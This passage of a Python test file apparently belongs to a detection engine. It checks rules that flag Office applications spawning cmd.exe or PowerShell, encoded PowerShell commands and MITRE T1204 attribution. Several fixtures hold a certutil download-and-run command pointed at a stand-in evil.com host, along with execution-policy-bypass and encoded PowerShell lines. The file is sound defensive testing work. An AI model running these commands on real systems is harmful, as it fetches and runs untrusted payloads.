        "process": {
            "name": "cmd.exe",
            "command_line": "cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:payload.exe",
            "ppid": 100,
            "pid": 200,
        },
    }
    parent_event = NormalizedEvent(
        event_id=parent_raw["event_id"],
        timestamp=parent_raw["timestamp"],
        source="jsonl",
        raw=parent_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=parent_raw["process"]["name"],
            command_line=parent_raw["process"]["command_line"],
            ppid=parent_raw["process"]["ppid"],
            pid=parent_raw["process"]["pid"],
            user="user-1",
        ),
    )
    child_event = NormalizedEvent(
        event_id=child_raw["event_id"],
        timestamp=child_raw["timestamp"],
        source="jsonl",
        raw=child_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=child_raw["process"]["name"],
            command_line=child_raw["process"]["command_line"],
            ppid=child_raw["process"]["ppid"],
            pid=child_raw["process"]["pid"],
            user="user-1",
        ),
    )
    results = WindowsCommandShellRule().evaluate([parent_event, child_event])
    assert results == []


def test_pid_fallback_ambiguous_candidates_no_alert() -> None:
    """Multiple parent candidates with same (host, pid) -> ambiguous, no alert."""
    parent1_raw = {
        "event_id": "evt-amb-1-parent",
        "timestamp": "2024-01-01T00:00:00Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "WINWORD.EXE",
            "command_line": "WINWORD.EXE /safe",
            "ppid": None,
            "pid": 100,
        },
    }
    parent2_raw = {
        "event_id": "evt-amb-2-parent",
        "timestamp": "2024-01-01T00:00:00Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "WINWORD.EXE",
            "command_line": "WINWORD.EXE /safe",
            "ppid": None,
            "pid": 100,
        },
    }
    child_raw = {
        "event_id": "evt-amb-child",
        "timestamp": "2024-01-01T00:00:01Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "cmd.exe",
            "command_line": "cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:payload.exe",
            "ppid": 100,
            "pid": 200,
        },
    }
    parent1_event = NormalizedEvent(
        event_id=parent1_raw["event_id"],
        timestamp=parent1_raw["timestamp"],
        source="jsonl",
        raw=parent1_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=parent1_raw["process"]["name"],
            command_line=parent1_raw["process"]["command_line"],
            ppid=parent1_raw["process"]["ppid"],
            pid=parent1_raw["process"]["pid"],
            user="user-1",
        ),
    )
    parent2_event = NormalizedEvent(
        event_id=parent2_raw["event_id"],
        timestamp=parent2_raw["timestamp"],
        source="jsonl",
        raw=parent2_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=parent2_raw["process"]["name"],
            command_line=parent2_raw["process"]["command_line"],
            ppid=parent2_raw["process"]["ppid"],
            pid=parent2_raw["process"]["pid"],
            user="user-1",
        ),
    )
    child_event = NormalizedEvent(
        event_id=child_raw["event_id"],
        timestamp=child_raw["timestamp"],
        source="jsonl",
        raw=child_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=child_raw["process"]["name"],
            command_line=child_raw["process"]["command_line"],
            ppid=child_raw["process"]["ppid"],
            pid=child_raw["process"]["pid"],
            user="user-1",
        ),
    )
    results = WindowsCommandShellRule().evaluate(
        [parent1_event, parent2_event, child_event]
    )
    # Ambiguous PID match (two candidates) -> no alert
    assert results == []


def test_st018_st019_ground_truth_labels() -> None:
    """build_event_ground_truth labels st-018 events suspicious/powershell and
    st-019 events benign/none, keyed by scenario-scoped event ids."""
    from datetime import datetime, UTC

    from sentinelforge.datasets.ground_truth_labels import build_event_ground_truth
    from sentinelforge.datasets.scenarios import ScenarioLibrary

    lib = ScenarioLibrary()
    hosts = ["HOST-1", "HOST-2"]
    users = ["alice", "bob"]
    start = datetime(2026, 1, 1, 0, 0, 0, tzinfo=UTC)
    dataset_id = "sentinelforge-ds-p51-dev"
    events: list[dict] = []
    scenario_entries = []
    for sid, seed in (("scenario-st-018", 11), ("scenario-st-019", 12)):
        scenario = lib.get(sid)
        assert scenario is not None
        ev, _, _ = scenario.generate(
            seed=seed, start_time=start, hosts=hosts, users=users
        )
        events.extend(ev)
        scenario_entries.append(
            {
                "scenario_id": scenario.scenario_id,
                "classification": scenario.classification,
                "expected_detection_category": scenario.expected_detection_category,
                "expected_severity_range": scenario.expected_severity_range,
                "explanation": scenario.explanation,
                "event_ids": [e["event_id"] for e in ev],
            }
        )

    labels = build_event_ground_truth(dataset_id, events, scenario_entries)
    st018_ids = {f"scenario-st-018-evt-{i:03d}" for i in range(1, 11)}
    st019_ids = {f"scenario-st-019-evt-{i:03d}" for i in range(1, 11)}
    for eid in st018_ids:
        entry = labels.get_entry(eid)
        assert entry is not None
        assert entry.classification == "suspicious"
        assert entry.expected_detection_categories == ("powershell",)
    for eid in st019_ids:
        entry = labels.get_entry(eid)
        assert entry is not None
        assert entry.classification == "benign"
        assert entry.expected_detection_categories == ("none",)
    assert len(labels.entries) == 20


def _dev_generate(scenario, seed: int):
    """Generate dev scenario events without touching the Scenario constructor.

    The declared event count is read from the concrete scenario class's
    existing ``expected_event_count`` class attribute — no change to the
    Scenario constructor interface.
    """
    from datetime import datetime, UTC

    hosts = ["HOST-1", "HOST-2"]
    users = ["alice", "bob"]
    start = datetime(2026, 1, 1, 0, 0, 0, tzinfo=UTC)
    ev, _, _ = scenario.generate(seed=seed, start_time=start, hosts=hosts, users=users)
    return ev


def test_st016_event_count_matches_declared() -> None:
    """scenario-st-016 (benign PowerShell) declares and produces 5 events.

    Assertion reads the existing ``expected_event_count`` class attribute — no
    change to the Scenario constructor interface.
    """
    from sentinelforge.datasets.scenarios import (
        BenignPowerShellVariantsScenario,
        ScenarioLibrary,
    )

    scenario = ScenarioLibrary().get("scenario-st-016")
    assert scenario is not None
    events = _dev_generate(scenario, seed=21)
    assert BenignPowerShellVariantsScenario.expected_event_count == 5
    assert len(events) == BenignPowerShellVariantsScenario.expected_event_count


def test_st017_event_count_matches_declared() -> None:
    """scenario-st-017 (suspicious PowerShell) declares and produces 5 events."""
    from sentinelforge.datasets.scenarios import (
        ScenarioLibrary,
        SuspiciousPowerShellExecutionScenario,
    )

    scenario = ScenarioLibrary().get("scenario-st-017")
    assert scenario is not None
    events = _dev_generate(scenario, seed=22)
    assert SuspiciousPowerShellExecutionScenario.expected_event_count == 5
    assert len(events) == SuspiciousPowerShellExecutionScenario.expected_event_count


def test_st018_event_count_matches_declared() -> None:
    """scenario-st-018 (bulk suspicious PowerShell) declares and produces 10 events."""
    from sentinelforge.datasets.scenarios import (
        ScenarioLibrary,
        SuspiciousPowerShellBulkExecutionScenario,
    )

    scenario = ScenarioLibrary().get("scenario-st-018")
    assert scenario is not None
    events = _dev_generate(scenario, seed=23)
    assert SuspiciousPowerShellBulkExecutionScenario.expected_event_count == 10
    assert len(events) == SuspiciousPowerShellBulkExecutionScenario.expected_event_count


def test_st019_event_count_matches_declared() -> None:
    """scenario-st-019 (bulk benign PowerShell) declares and produces 10 events."""
    from sentinelforge.datasets.scenarios import (
        BenignPowerShellBulkVariantsScenario,
        ScenarioLibrary,
    )

    scenario = ScenarioLibrary().get("scenario-st-019")
    assert scenario is not None
    events = _dev_generate(scenario, seed=24)
    assert BenignPowerShellBulkVariantsScenario.expected_event_count == 10
    assert len(events) == BenignPowerShellBulkVariantsScenario.expected_event_count


# ----------------------------------------------------------- MITRE regression


def test_benign_powershell_flags_only_no_t1204():
    """Word spawning PowerShell with a flags-only command line and no file
    activity event type must NOT assign T1204.002 (Malicious File)."""
    parent = _make_process_event(
        "evt-parent", "WINWORD.EXE", pid=100, event_type="process.create"
    )
    child = _make_process_event(
        "evt-child",
        "powershell.exe",
        command_line="powershell.exe -ExecutionPolicy Bypass -NoProfile",
        ppid=100,
        pid=200,
        event_type="process.create",
    )
    results = SuspiciousProcessTreeRule().evaluate([parent, child])
    assert len(results) == 1
    assert (
        "mitre_attack_technique" not in results[0].metadata
        or results[0].metadata["mitre_attack_technique"] != "T1204"
    )


def test_file_activity_without_process_execution_no_t1204():
    """File activity event type without a file operand in the command line
    must NOT assign T1204.002."""
    parent = _make_process_event(
        "evt-parent", "WINWORD.EXE", pid=100, event_type="file.create"
    )
    child = _make_process_event(
        "evt-child",
        "powershell.exe",
        command_line="powershell.exe -ExecutionPolicy Bypass",
        ppid=100,
        pid=200,
        event_type="file.create",
    )
    results = SuspiciousProcessTreeRule().evaluate([parent, child])
    assert len(results) == 1
    assert (
        "mitre_attack_technique" not in results[0].metadata
        or results[0].metadata["mitre_attack_technique"] != "T1204"
    )


# ---------------------------------------------------------------------------
# MITRE event correlation regression tests
# ---------------------------------------------------------------------------


def _make_file_activity_event(
    event_id: str,
    timestamp: str,
    file_path: str,
    host: str = "host-1",
    user: str = "user-1",
    event_type: str = "file.create",
    parent_app: str = "WINWORD.EXE",
):
    raw = {
        "event_id": event_id,
        "timestamp": timestamp,
        "event_type": event_type,
        "user": user,
        "host": host,
        "FileName": file_path,
        "process": {
            "name": parent_app,
            "command_line": f'{parent_app} /file "{file_path}"',
            "pid": 999,
        },
    }
    return NormalizedEvent(
        event_id=event_id,
        timestamp=timestamp,
        source="jsonl",
        raw=raw,
        event_type=event_type,
        user=user,
        host=host,
        process=ProcessInfo(
            name=parent_app,
            command_line=f'{parent_app} /file "{file_path}"',
            pid=999,
            user=user,
        ),
    )


def test_file_event_correlated_with_process_execution_t1204():
    """A file download event followed by a suspicious process execution on the
    same host/user with matching script path, within the time window, produces
    T1204.002 attribution.

    Scenario: Word (document handler) downloads payload.ps1, then PowerShell
    executes it — classic malicious file user-execution pattern.
    """
    # File download event: Word downloads a PowerShell script.
    file_event = _make_file_activity_event(
        event_id="evt-file-download",
        timestamp="2024-01-01T00:00:00Z",
        file_path="C:\\Users\\user-1\\Downloads\\payload.ps1",
        host="host-1",
        user="user-1",
        event_type="file.download",
        parent_app="WINWORD.EXE",
    )
    # Process execution event: Word spawning PowerShell executing the script.
    parent = _make_process_event(
        "evt-parent",
        "WINWORD.EXE",
        pid=100,
        event_type="process.create",
        host="host-1",
        user="user-1",
    )
    child = _make_process_event(
        "evt-child",
        "powershell.exe",
        command_line="powershell.exe -ExecutionPolicy Bypass -File "
        "C:\\Users\\user-1\\Downloads\\payload.ps1",
        ppid=100,
        pid=200,
        event_type="process.create",
        host="host-1",
        user="user-1",
        timestamp="2024-01-01T00:00:30Z",  # 30s after file download
    )
    results = SuspiciousProcessTreeRule().evaluate([file_event, parent, child])
    assert len(results) == 1
    assert results[0].metadata.get("mitre_attack_technique") == "T1204"
    assert results[0].metadata.get("mitre_attack_subtechnique") == "T1204.002"


def test_unrelated_file_event_no_t1204():
    """A file activity event for a different file does not produce T1204.002
    when the process execution references a different file."""
    file_event = _make_file_activity_event(
        event_id="evt-file",
        timestamp="2024-01-01T00:00:00Z",
        file_path="C:\\temp\\benign.doc",
        host="host-1",
        user="user-1",
    )
    parent = _make_process_event(
        "evt-parent", "WINWORD.EXE", pid=100, event_type="process.create"
    )
    child = _make_process_event(
        "evt-child",
        "powershell.exe",
        command_line="powershell.exe -File C:\\temp\\payload.ps1",
        ppid=100,
        pid=200,
        event_type="process.create",
        host="host-1",
        user="user-1",
        timestamp="2024-01-01T00:00:30Z",
    )
    results = SuspiciousProcessTreeRule().evaluate([file_event, parent, child])
    assert len(results) == 1
    assert (
        "mitre_attack_technique" not in results[0].metadata
        or results[0].metadata["mitre_attack_technique"] != "T1204"
    )


def test_wrong_host_no_t1204():
    """File activity on a different host does not correlate."""
    file_event = _make_file_activity_event(
        event_id="evt-file",
        timestamp="2024-01-01T00:00:00Z",
        file_path="C:\\temp\\payload.ps1",
        host="host-other",  # different host
        user="user-1",
    )
    parent = _make_process_event(
        "evt-parent", "WINWORD.EXE", pid=100, event_type="process.create"
    )
    child = _make_process_event(
        "evt-child",
        "powershell.exe",
        command_line="powershell.exe -File C:\\temp\\payload.ps1",
        ppid=100,
        pid=200,
        event_type="process.create",
        host="host-1",
        user="user-1",
        timestamp="2024-01-01T00:00:30Z",
    )
    results = SuspiciousProcessTreeRule().evaluate([file_event, parent, child])
    assert len(results) == 1
    assert (
        "mitre_attack_technique" not in results[0].metadata
        or results[0].metadata["mitre_attack_technique"] != "T1204"
    )


def test_wrong_user_no_t1204():
    """File activity for a different user does not correlate."""
    file_event = _make_file_activity_event(
        event_id="evt-file",
        timestamp="2024-01-01T00:00:00Z",
        file_path="C:\\temp\\payload.ps1",
        host="host-1",
        user="user-other",  # different user
    )
    parent = _make_process_event(
        "evt-parent", "WINWORD.EXE", pid=100, event_type="process.create"
    )
    child = _make_process_event(
        "evt-child",
        "powershell.exe",
        command_line="powershell.exe -File C:\\temp\\payload.ps1",
        ppid=100,
        pid=200,
        event_type="process.create",
        host="host-1",
        user="user-1",
        timestamp="2024-01-01T00:00:30Z",
    )
    results = SuspiciousProcessTreeRule().evaluate([file_event, parent, child])
    assert len(results) == 1
    assert (
        "mitre_attack_technique" not in results[0].metadata
        or results[0].metadata["mitre_attack_technique"] != "T1204"
    )


def test_event_outside_correlation_window_no_t1204():
    """File activity outside the configurable time window does not correlate."""
    file_event = _make_file_activity_event(
        event_id="evt-file",
        timestamp="2024-01-01T00:00:00Z",
        file_path="C:\\temp\\payload.doc",
        host="host-1",
        user="user-1",
    )
    parent = _make_process_event(
        "evt-parent", "WINWORD.EXE", pid=100, event_type="process.create"
    )
    child = _make_process_event(
        "evt-child",
        "powershell.exe",
        command_line="powershell.exe -File C:\\temp\\payload.doc",
        ppid=100,
        pid=200,
        event_type="process.create",
        host="host-1",
        user="user-1",
        timestamp="2024-01-01T00:10:00Z",  # 10 minutes later — outside 300s window
    )
    results = SuspiciousProcessTreeRule().evaluate([file_event, parent, child])
    assert len(results) == 1
    assert (
        "mitre_attack_technique" not in results[0].metadata
        or results[0].metadata["mitre_attack_technique"] != "T1204"
    )


def test_no_file_activity_no_t1204():
    """Process execution without any file activity event does not produce T1204.002."""
    parent = _make_process_event(
        "evt-parent", "WINWORD.EXE", pid=100, event_type="process.create"
    )
    child = _make_process_event(
        "evt-child",
        "powershell.exe",
        command_line="powershell.exe -ExecutionPolicy Bypass -NoProfile",
        ppid=100,
        pid=200,
        event_type="process.create",
    )
    results = SuspiciousProcessTreeRule().evaluate([parent, child])
    assert len(results) == 1
    assert (
        "mitre_attack_technique" not in results[0].metadata
        or results[0].metadata["mitre_attack_technique"] != "T1204"
    )


# ---------------------------------------------------------------------------
# P5.2.2 regression tests: PowerShell executable matching
# ---------------------------------------------------------------------------


def test_powershell_exe_benign_no_alert() -> None:
    """powershell.exe with ordinary command must not trigger encoded indicator."""
    parent, child = _cmd_command(
        event_id="evt-ps-01",
        parent_name="WINWORD.EXE",
        parent_pid=100,
        pid=200,
        ppid=100,
        command_line="powershell.exe -Command Get-Process",
    )
    results = WindowsCommandShellRule().evaluate([parent, child])
    assert results == []


def test_pwsh_exe_benign_no_alert() -> None:
    """pwsh.exe with ordinary command must not trigger encoded indicator."""
    parent, child = _cmd_command(
        event_id="evt-ps-02",
        parent_name="WINWORD.EXE",
        parent_pid=100,
        pid=200,
        ppid=100,
        command_line="pwsh.exe -NoProfile -Command Get-Date",
    )
    results = WindowsCommandShellRule().evaluate([parent, child])
    assert results == []


def test_powershell_exe_encoded_triggers() -> None:
    """powershell.exe with encoded command must trigger alert."""
    parent, child = _cmd_command(
        event_id="evt-ps-03",
        parent_name="WINWORD.EXE",
        parent_pid=100,
        pid=200,
        ppid=100,
        command_line="powershell.exe -EncodedCommand SQBuAGwAbwBhAGQA",
    )
    results = WindowsCommandShellRule().evaluate([parent, child])
    assert len(results) == 1
    assert results[0].metadata["indicators"] == ["powershell_encoded"]


def test_pwsh_exe_encoded_triggers() -> None:
    """pwsh.exe with encoded command must trigger alert."""
    parent, child = _cmd_command(
        event_id="evt-ps-04",
        parent_name="WINWORD.EXE",
        parent_pid=100,
        pid=200,
        ppid=100,
        command_line="pwsh.exe -enc AAAA",
    )
    results = WindowsCommandShellRule().evaluate([parent, child])
    assert len(results) == 1
    assert results[0].metadata["indicators"] == ["powershell_encoded"]


def test_full_path_powershell_encoded_triggers() -> None:
    """Full Windows path powershell.exe with encoded command triggers alert."""
    parent, child = _cmd_command(
        event_id="evt-ps-05",
        parent_name="WINWORD.EXE",
        parent_pid=100,
        pid=200,
        ppid=100,
        command_line="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -EncodedCommand SQBuAGwAbwBhAGQA",
    )
    results = WindowsCommandShellRule().evaluate([parent, child])
    assert len(results) == 1
    assert results[0].metadata["indicators"] == ["powershell_encoded"]


def test_full_path_pwsh_encoded_triggers() -> None:
    """Full Windows path pwsh.exe with encoded command triggers alert."""
    parent, child = _cmd_command(
        event_id="evt-ps-06",
        parent_name="WINWORD.EXE",
        parent_pid=100,
        pid=200,
        ppid=100,
        command_line="C:\\Program Files\\PowerShell\\7\\pwsh.exe -enc AAAA",
    )
    results = WindowsCommandShellRule().evaluate([parent, child])
    assert len(results) == 1
    assert results[0].metadata["indicators"] == ["powershell_encoded"]


def test_full_path_powershell_benign_no_alert() -> None:
    """Full path powershell.exe with benign arguments does not trigger."""
    parent, child = _cmd_command(
        event_id="evt-ps-07",
        parent_name="WINWORD.EXE",
        parent_pid=100,
        pid=200,
        ppid=100,
        command_line="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -Command Get-Process",
    )
    results = WindowsCommandShellRule().evaluate([parent, child])
    assert results == []


def test_powershell_substring_boundary_no_alert() -> None:
    """'powershell' as substring inside unrelated command must not trigger."""
    parent, child = _cmd_command(
        event_id="evt-ps-08",
        parent_name="WINWORD.EXE",
        parent_pid=100,
        pid=200,
        ppid=100,
        command_line="notpowershell.exe -EncodedCommand SQBuAGwAbwBhAGQA",
    )
    results = WindowsCommandShellRule().evaluate([parent, child])
    assert results == []


# ---------------------------------------------------------------------------
# P5.2.2 regression tests: Child detection restricted to process.create
# ---------------------------------------------------------------------------


def test_network_event_containing_cmd_exe_no_alert() -> None:
    """A network.connection event containing cmd.exe must not generate alert."""
    parent_raw = {
        "event_id": "evt-net-parent",
        "timestamp": "2024-01-01T00:00:00Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "WINWORD.EXE",
            "command_line": "WINWORD.EXE /safe",
            "ppid": None,
            "pid": 100,
            "ProcessGuid": "{PARENT-GUID}",
        },
    }
    parent_event = NormalizedEvent(
        event_id=parent_raw["event_id"],
        timestamp=parent_raw["timestamp"],
        source="jsonl",
        raw=parent_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=parent_raw["process"]["name"],
            command_line=parent_raw["process"]["command_line"],
            ppid=parent_raw["process"]["ppid"],
            pid=parent_raw["process"]["pid"],
            user="user-1",
            process_guid=parent_raw["process"].get("ProcessGuid"),
        ),
    )
    # Network event with cmd.exe in command_line - must NOT be evaluated as child
    network_raw = {
        "event_id": "evt-net-child",
        "timestamp": "2024-01-01T00:00:01Z",
        "event_type": "network.connection",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "cmd.exe",
            "command_line": "cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:\\payload.exe",
            "ppid": 100,
            "pid": 200,
            "ProcessGuid": "{CHILD-GUID}",
            "ParentProcessGuid": "{PARENT-GUID}",
        },
    }
    network_event = NormalizedEvent(
        event_id=network_raw["event_id"],
        timestamp=network_raw["timestamp"],
        source="jsonl",
        raw=network_raw,
        event_type="network.connection",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=network_raw["process"]["name"],
            command_line=network_raw["process"]["command_line"],
            ppid=network_raw["process"]["ppid"],
            pid=network_raw["process"]["pid"],
            user="user-1",
            process_guid=network_raw["process"].get("ProcessGuid"),
            parent_process_guid=network_raw["process"].get("ParentProcessGuid"),
        ),
    )
    results = WindowsCommandShellRule().evaluate([parent_event, network_event])
    assert results == []


def test_file_event_containing_cmd_exe_no_alert() -> None:
    """A file.create event containing cmd.exe must not generate alert."""
    parent_raw = {
        "event_id": "evt-file-parent",
        "timestamp": "2024-01-01T00:00:00Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "WINWORD.EXE",
            "command_line": "WINWORD.EXE /safe",
            "ppid": None,
            "pid": 100,
            "ProcessGuid": "{PARENT-GUID}",
        },
    }
    parent_event = NormalizedEvent(
        event_id=parent_raw["event_id"],
        timestamp=parent_raw["timestamp"],
        source="jsonl",
        raw=parent_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=parent_raw["process"]["name"],
            command_line=parent_raw["process"]["command_line"],
            ppid=parent_raw["process"]["ppid"],
            pid=parent_raw["process"]["pid"],
            user="user-1",
            process_guid=parent_raw["process"].get("ProcessGuid"),
        ),
    )
    file_raw = {
        "event_id": "evt-file-child",
        "timestamp": "2024-01-01T00:00:01Z",
        "event_type": "file.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "cmd.exe",
            "command_line": "cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:\\payload.exe",
            "ppid": 100,
            "pid": 200,
            "ProcessGuid": "{CHILD-GUID}",
            "ParentProcessGuid": "{PARENT-GUID}",
        },
    }
    file_event = NormalizedEvent(
        event_id=file_raw["event_id"],
        timestamp=file_raw["timestamp"],
        source="jsonl",
        raw=file_raw,
        event_type="file.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=file_raw["process"]["name"],
            command_line=file_raw["process"]["command_line"],
            ppid=file_raw["process"]["ppid"],
            pid=file_raw["process"]["pid"],
            user="user-1",
            process_guid=file_raw["process"].get("ProcessGuid"),
            parent_process_guid=file_raw["process"].get("ParentProcessGuid"),
        ),
    )
    results = WindowsCommandShellRule().evaluate([parent_event, file_event])
    assert results == []


def test_dns_event_containing_cmd_exe_no_alert() -> None:
    """A dns.query event containing cmd.exe must not generate alert."""
    parent_raw = {
        "event_id": "evt-dns-parent",
        "timestamp": "2024-01-01T00:00:00Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "WINWORD.EXE",
            "command_line": "WINWORD.EXE /safe",
            "ppid": None,
            "pid": 100,
            "ProcessGuid": "{PARENT-GUID}",
        },
    }
    parent_event = NormalizedEvent(
        event_id=parent_raw["event_id"],
        timestamp=parent_raw["timestamp"],
        source="jsonl",
        raw=parent_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=parent_raw["process"]["name"],
            command_line=parent_raw["process"]["command_line"],
            ppid=parent_raw["process"]["ppid"],
            pid=parent_raw["process"]["pid"],
            user="user-1",
            process_guid=parent_raw["process"].get("ProcessGuid"),
        ),
    )
    dns_raw = {
        "event_id": "evt-dns-child",
        "timestamp": "2024-01-01T00:00:01Z",
        "event_type": "dns.query",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "cmd.exe",
            "command_line": "cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:\\payload.exe",
            "ppid": 100,
            "pid": 200,
            "ProcessGuid": "{CHILD-GUID}",
            "ParentProcessGuid": "{PARENT-GUID}",
        },
    }
    dns_event = NormalizedEvent(
        event_id=dns_raw["event_id"],
        timestamp=dns_raw["timestamp"],
        source="jsonl",
        raw=dns_raw,
        event_type="dns.query",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=dns_raw["process"]["name"],
            command_line=dns_raw["process"]["command_line"],
            ppid=dns_raw["process"]["ppid"],
            pid=dns_raw["process"]["pid"],
            user="user-1",
            process_guid=dns_raw["process"].get("ProcessGuid"),
            parent_process_guid=dns_raw["process"].get("ParentProcessGuid"),
        ),
    )
    results = WindowsCommandShellRule().evaluate([parent_event, dns_event])
    assert results == []


# ---------------------------------------------------------------------------
# P5.2.2 regression tests: PID fallback timestamp validation
# ---------------------------------------------------------------------------


def test_pid_fallback_valid_timestamps_with_offset() -> None:
    """Valid PID fallback with timezone-aware timestamps and parent before child
    must produce an alert."""
    parent_raw = {
        "event_id": "evt-ts-off-parent",
        "timestamp": "2024-01-01T00:00:00+00:00",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "WINWORD.EXE",
            "command_line": "WINWORD.EXE /safe",
            "ppid": None,
            "pid": 100,
        },
    }
    child_raw = {
        "event_id": "evt-ts-off-child",
        "timestamp": "2024-01-01T00:00:01+00:00",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "cmd.exe",
            "command_line": "cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:payload.exe",
            "ppid": 100,
            "pid": 200,
        },
    }
    parent_event = NormalizedEvent(
        event_id=parent_raw["event_id"],
        timestamp=parent_raw["timestamp"],
        source="jsonl",
        raw=parent_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=parent_raw["process"]["name"],
            command_line=parent_raw["process"]["command_line"],
            ppid=parent_raw["process"]["ppid"],
            pid=parent_raw["process"]["pid"],
            user="user-1",
        ),
    )
    child_event = NormalizedEvent(
        event_id=child_raw["event_id"],
        timestamp=child_raw["timestamp"],
        source="jsonl",
        raw=child_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=child_raw["process"]["name"],
            command_line=child_raw["process"]["command_line"],
            ppid=child_raw["process"]["ppid"],
            pid=child_raw["process"]["pid"],
            user="user-1",
        ),
    )
    results = WindowsCommandShellRule().evaluate([parent_event, child_event])
    assert len(results) == 1
    assert results[0].metadata["parent_name"] == "winword"


def test_pid_fallback_invalid_parent_timestamp_no_alert() -> None:
    """Invalid parent timestamp -> PID fallback fails closed."""
    parent_raw = {
        "event_id": "evt-ts-invalid-parent",
        "timestamp": "not-a-timestamp",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "WINWORD.EXE",
            "command_line": "WINWORD.EXE /safe",
            "ppid": None,
            "pid": 100,
        },
    }
    child_raw = {
        "event_id": "evt-ts-invalid-child",
        "timestamp": "2024-01-01T00:00:01Z",
        "event_type": "process.create",
        "user": "user-1",
        "host": "host-1",
        "process": {
            "name": "cmd.exe",
            "command_line": "cmd.exe /c certutil -urlcache -f http://evil.com/payload.exe C:payload.exe",
            "ppid": 100,
            "pid": 200,
        },
    }
    parent_event = NormalizedEvent(
        event_id=parent_raw["event_id"],
        timestamp=parent_raw["timestamp"],
        source="jsonl",
        raw=parent_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=parent_raw["process"]["name"],
            command_line=parent_raw["process"]["command_line"],
            ppid=parent_raw["process"]["ppid"],
            pid=parent_raw["process"]["pid"],
            user="user-1",
        ),
    )
    child_event = NormalizedEvent(
        event_id=child_raw["event_id"],
        timestamp=child_raw["timestamp"],
        source="jsonl",
        raw=child_raw,
        event_type="process.create",
        user="user-1",
        host="host-1",
        process=ProcessInfo(
            name=child_raw["process"]["name"],
            command_line=child_raw["process"]["command_line"],
            ppid=child_raw["process"]["ppid"],
            pid=child_raw["process"]["pid"],
            user="user-1",
        ),
    )
    results = WindowsCommandShellRule().evaluate([parent_event, child_event])
    assert results == []
